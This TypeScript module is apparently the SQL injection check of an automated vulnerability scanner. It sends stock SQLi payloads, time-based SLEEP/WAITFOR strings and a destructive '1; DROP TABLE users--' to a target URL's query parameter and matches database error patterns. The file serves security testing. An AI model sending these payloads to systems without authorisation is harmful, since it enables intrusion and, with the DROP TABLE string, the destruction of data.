// SQL Injection vulnerability verifier

import type { PotentialVulnerability } from '../llm/types.js';
import type { VerificationResult, Evidence, TestedPayload } from './types.js';

// Common SQLi payloads
const SQLI_PAYLOADS = [
  "' OR '1'='1",
  "' OR '1'='1' --",
  "1' OR '1'='1",
  "admin'--",
  "' UNION SELECT NULL--",
  "1; DROP TABLE users--",
  "' AND 1=1--",
  "' AND 1=2--",
];

// Error-based detection patterns
const SQLI_ERROR_PATTERNS = [
  /sql syntax/i,
  /mysql_fetch/i,
  /ORA-\d{5}/i,
  /PostgreSQL.*ERROR/i,
  /SQLite.*error/i,
  /ODBC.*Driver/i,
  /Microsoft.*SQL.*Server/i,
  /unclosed quotation mark/i,
  /quoted string not properly terminated/i,
  /syntax error.*near/i,
];

// Time-based detection (response time difference)
const TIME_BASED_PAYLOADS = [
  "'; WAITFOR DELAY '0:0:5'--",
  "'; SELECT SLEEP(5)--",
  "' OR SLEEP(5)--",
];

export interface SQLiTestOptions {
  maxPayloads?: number;
  timeout?: number;
  enableTimeBased?: boolean;
}

/**
 * Test for SQL injection vulnerability
 */
export async function testSQLInjection(
  url: string,
  paramName: string,
  options?: SQLiTestOptions
): Promise<VerificationResult> {
  const maxPayloads = options?.maxPayloads || 5;
  const testedPayloads: TestedPayload[] = [];
  let confirmed = false;
  let evidence: Evidence | undefined;

  const payloadsToTest = SQLI_PAYLOADS.slice(0, maxPayloads);

  // First, get baseline response
  let baselineResponse: string | null = null;
  try {
    const baselineUrl = buildTestUrl(url, paramName, 'test');
    const response = await fetchWithTimeout(baselineUrl, options?.timeout || 10000);
    baselineResponse = await response.text();
  } catch {
    // Continue without baseline
  }

  for (const payload of payloadsToTest) {
    try {
      const testUrl = buildTestUrl(url, paramName, payload);
      const response = await fetchWithTimeout(testUrl, options?.timeout || 10000);
      const responseText = await response.text();

      const isVulnerable = checkSQLiIndicators(responseText, baselineResponse);

      testedPayloads.push({
        payload,
        success: isVulnerable,
        response: responseText.substring(0, 500),
      });

      if (isVulnerable && !confirmed) {
        confirmed = true;
        evidence = {
          payload,
          request: `GET ${testUrl}`,
          response: responseText.substring(0, 1000),
          explanation: `SQL injection indicators detected with payload "${payload}"`,
        };
      }
    } catch (error) {
      testedPayloads.push({
        payload,
        success: false,
        response: `Error: ${(error as Error).message}`,
      });
    }
  }

  return {
    vulnerability: createSQLiVulnerability(url, paramName),
    confirmed,
    evidence,
    testedPayloads,
  };
}

/**
 * Check for SQL injection indicators
 */
function checkSQLiIndicators(response: string, baseline: string | null): boolean {
  // Check for SQL error messages
  for (const pattern of SQLI_ERROR_PATTERNS) {
    if (pattern.test(response)) {
      return true;
    }
  }

  // Check for significant response difference (potential boolean-based)
  if (baseline && Math.abs(response.length - baseline.length) > baseline.length * 0.5) {
    // Significant length difference might indicate SQLi
    return true;
  }

  return false;
}

/**
 * Build test URL with payload
 */
function buildTestUrl(baseUrl: string, paramName: string, payload: string): string {
  const url = new URL(baseUrl);
  url.searchParams.set(paramName, payload);
  return url.toString();
}

/**
 * Create SQLi vulnerability object
 */
function createSQLiVulnerability(url: string, paramName: string): PotentialVulnerability {
  return {
    type: 'sqli',
    location: url,
    selector: `param:${paramName}`,
    confidence: 0.5,
    reasoning: `Parameter ${paramName} may be vulnerable to SQL injection`,
  };
}

/**
 * Fetch with timeout
 */
async function fetchWithTimeout(url: string, timeout: number): Promise<Response> {
  const controller = new AbortController();
  const timeoutId = setTimeout(() => controller.abort(), timeout);

  try {
    return await fetch(url, { signal: controller.signal });
  } finally {
    clearTimeout(timeoutId);
  }
}

export { SQLI_PAYLOADS, SQLI_ERROR_PATTERNS };
